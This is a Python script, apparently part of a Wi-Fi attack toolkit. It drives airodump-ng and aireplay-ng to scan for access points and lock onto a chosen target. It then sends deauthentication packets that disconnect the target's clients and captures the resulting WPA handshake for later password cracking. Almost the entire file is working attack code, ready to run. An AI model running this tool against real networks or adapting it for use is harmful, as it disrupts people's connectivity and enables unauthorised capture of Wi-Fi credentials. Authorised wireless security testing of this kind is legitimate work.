#!/usr/bin/env python3
import os
import sys
import subprocess
import time
import glob
from rich.console import Console
from rich.panel import Panel
from rich.prompt import IntPrompt
from utils import run, check_root, is_monitor_active, console, CAPTURE_DIR

def get_monitor_interface():
    # Find any active monitor interface
    retcode, out, _ = run(["iw", "dev"], suppress_errors=True)
    if retcode == 0:
        for line in out.splitlines():
            if "Interface" in line:
                iface = line.split()[1]
                if iface.endswith('mon') or is_monitor_active(iface):
                    return iface
    return None

def scan_for_targets(monitor_interface, duration=15):
    if not is_monitor_active(monitor_interface):
        console.print(f"[red]Monitor mode is not active on [bold]{monitor_interface}[/bold]. Enable it first to scan for targets.[/red]")
        return []

    console.print(f"[cyan]Scanning for targets on [bold]{monitor_interface}[/bold] for {duration} seconds...[/cyan]")
    temp_prefix = os.path.join("/tmp", f"firefly_scan_{int(time.time())}")
    temp_csv_file = f"{temp_prefix}-01.csv"
    
    # Clean up previous temporary files if any
    for f in glob.glob(f"{temp_prefix}*"):
        os.remove(f)

    # Run airodump-ng in a subprocess to parse the CSV later
    scan_proc = subprocess.Popen([
        "airodump-ng", "--band", "abg", "--write", temp_prefix, 
        "--output-format", "csv", monitor_interface
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    with console.status("[bold green]Scanning... (Press Ctrl+C to stop early)[/bold green]", spinner="dots") as status:
        try:
            for _ in range(duration):
                time.sleep(1)
        except KeyboardInterrupt:
            console.print("\n[yellow]Scan interrupted by user.[/yellow]")
        finally:
            scan_proc.terminate()
            scan_proc.wait() # Ensure process is fully terminated
            console.print("[green]Scan finished.[/green]")

    targets = []
    if os.path.exists(temp_csv_file):
        with open(temp_csv_file, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            sections = content.split('\n\n') # airodump-ng separates APs and Stations with a blank line

            if len(sections) > 0:
                ap_data = sections[0].strip().split('\n')
                if len(ap_data) > 1: # Skip header line
                    for line in ap_data[1:]:
                        parts = line.split(',')
                        if len(parts) >= 14: # Ensure enough fields for AP data
                            try:
                                bssid = parts[0].strip()
                                channel = int(parts[3].strip())
                                power = int(parts[8].strip())
                                essid = parts[13].strip()

                                # Basic validation for BSSID and ESSID
                                if bssid != " (not associated)" and essid != "<length: 0>":
                                    targets.append({
                                        "bssid": bssid,
                                        "essid": essid if essid else "[Hidden ESSID]",
                                        "channel": channel,
                                        "power": power,
                                    })
                            except ValueError:
                                continue # Skip malformed lines
        
        # Clean up temporary files
        for f in glob.glob(f"{temp_prefix}*"):
            os.remove(f)
    else:
        console.print(f"[red]Scan file not found: {temp_csv_file}[/red]")

    return targets

def main():
    check_root()
    
    mon_iface = get_monitor_interface()
    if not mon_iface:
        console.print("[red]No monitor interface detected. Enable it first.[/red]")
        sys.exit(1)
    
    targets = scan_for_targets(mon_iface)
    if not targets:
        console.print("[red]No access points found or scan failed.[/red]")
        sys.exit(1)

    console.print("\n[bold]Discovered Access Points:[/bold]")
    for i, ap in enumerate(targets):
        console.print(f"{i+1}. BSSID: [cyan]{ap['bssid']}[/cyan], ESSID: [green]{ap['essid']}[/green], Channel: [yellow]{ap['channel']}[/yellow], Power: {ap['power']}")
    
    target_choice = IntPrompt.ask("Select target AP by number", choices=[str(i+1) for i in range(len(targets))])
    selected_ap = targets[int(target_choice)-1]

    bssid = selected_ap['bssid']
    channel = selected_ap['channel']
    
    console.print(f"[green]Selected target: ESSID: [bold]{selected_ap['essid']}[/bold], BSSID: [bold]{bssid}[/bold], Channel: [bold]{channel}[/bold][/green]")
    
    prefix = os.path.join(CAPTURE_DIR, f"capture_{int(time.time())}")

    console.print("[cyan]Starting targeted capture...[/cyan]")
    # Use -K 1 to wait for handshake if possible, or just -c and --bssid
    capture_proc = subprocess.Popen([
        "airodump-ng", "-c", str(channel), "--bssid", bssid, 
        "--write", prefix, mon_iface
    ], stdout=sys.stdout, stderr=sys.stderr)

    time.sleep(3)
    console.print("[red]Sending deauth packets (10)...[/red]")
    retcode, _, stderr = run(["aireplay-ng", "-0", "10", "-a", bssid, mon_iface])
    if retcode != 0:
        console.print(f"[red]Failed to send deauthentication packets. Stderr: {stderr}[/red]")

    console.print("\n[bold yellow]Waiting for handshake... Press Enter when done (airodump-ng will show 'WPA handshake' in the top right)[/bold yellow]")
    input()
    capture_proc.terminate()
    time.sleep(2) # Give it moment to finish writing the file

    cap_file_path = f"{prefix}-01.cap"
    if os.path.exists(cap_file_path) and os.path.getsize(cap_file_path) > 0:
        console.print(f"[green]Capture saved → {cap_file_path}[/green]")
    else:
        console.print(f"[red]Warning: Capture file {cap_file_path} not found or is empty.[/red]")

if __name__ == "__main__":
    main()
